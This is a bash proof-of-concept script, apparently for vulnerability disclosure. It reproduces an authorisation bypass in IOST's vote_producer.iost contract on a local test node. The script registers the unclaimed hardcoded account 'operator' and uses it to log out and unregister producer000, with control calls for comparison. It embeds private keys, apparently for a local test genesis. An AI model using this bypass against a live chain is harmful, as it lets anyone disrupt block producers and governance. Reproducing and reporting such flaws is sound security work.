#!/usr/bin/env bash
# zzvoteop: vote_producer.iost trusts hardcoded account name "operator"
# in _getAccountList(account) = [account, adminID, "operator"], used by
# _requireAuthList in applyRegister/applyUnregister/updateProducer/unregister/
# logInProducer/logOutProducer/voterWithdraw/candidateWithdraw.
# "operator" is not created by genesis (only admin/foundation/producer000/deadaddr).
# Any user can signUp "operator" and then pass requireAuth for arbitrary accounts.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iwaVO --expiration 90)
rm -rf /tmp/iwaVO; mkdir -p /tmp/iwaVO
sep() { echo; echo "===== $* ====="; }
store() { # key field
  curl -s -m 5 -X POST 127.0.0.1:30001/getContractStorage \
    -d "{\"id\":\"vote_producer.iost\",\"key\":\"$1\",\"field\":\"$2\",\"byField\":\"$2\",\"by_longest_chain\":true}"; echo
}
storeraw() { # key
  curl -s -m 5 -X POST 127.0.0.1:30001/getContractStorage \
    -d "{\"id\":\"vote_producer.iost\",\"key\":\"$1\",\"field\":\"\",\"by_longest_chain\":true}"; echo
}

cat > /tmp/vo.yml <<YML
acc:
  id: producer000
  seckey: "1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageVO
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pVO
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsVO
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageVO p2pVO logsVO; mkdir -p storageVO p2pVO logsVO
./bin/iserver -f /tmp/vo.yml > nodeVO.log 2>&1 &
echo $! > /tmp/nodeVO.pid
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 100 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 100000 --account admin 2>&1 | tail -1
sep "create normal account other000 (control)"
timeout 120 "${IW[@]}" account create other000 --account admin --initial_balance 50 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -1
sleep 2
sep "create attacker-owned account named operator (name free in genesis)"
timeout 120 "${IW[@]}" account create operator --account admin --initial_balance 50 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -1
sleep 2

sep "producerTable.producer000 BEFORE"
store producerTable producer000
sep "producerMap.producer000 BEFORE"
storeraw producerMap

sep "CONTROL: other000 -> vote_producer.iost.logOutProducer([producer000]) MUST FAIL"
timeout 120 "${IW[@]}" call vote_producer.iost logOutProducer '["producer000"]' --account other000 2>&1 | grep -aE "statusCode|message" | head -3

sep "EXPLOIT: operator -> vote_producer.iost.logOutProducer([producer000]) signed only by operator key"
timeout 120 "${IW[@]}" call vote_producer.iost logOutProducer '["producer000"]' --account operator 2>&1 | grep -aE "statusCode|message" | head -3
sleep 3

sep "producerTable.producer000 AFTER"
store producerTable producer000
sep "producerMap AFTER"
storeraw producerMap

sep "EXPLOIT2: operator -> applyUnregister([producer000])"
timeout 120 "${IW[@]}" call vote_producer.iost applyUnregister '["producer000"]' --account operator 2>&1 | grep -aE "statusCode|message" | head -3
sleep 3
sep "producerTable.producer000 AFTER applyUnregister"
store producerTable producer000

sep "CONTROL2: other000 -> applyUnregister([producer000]) MUST FAIL"
timeout 120 "${IW[@]}" call vote_producer.iost applyUnregister '["producer000"]' --account other000 2>&1 | grep -aE "statusCode|message" | head -3

sep "node alive? $(kill -0 $(cat /tmp/nodeVO.pid) 2>/dev/null && echo yes || echo no)"
grep -a -m3 'requireAuth' nodeVO.log | head -5
kill $(cat /tmp/nodeVO.pid) 2>/dev/null || true
echo "===== ZZVOTEOP DONE ====="
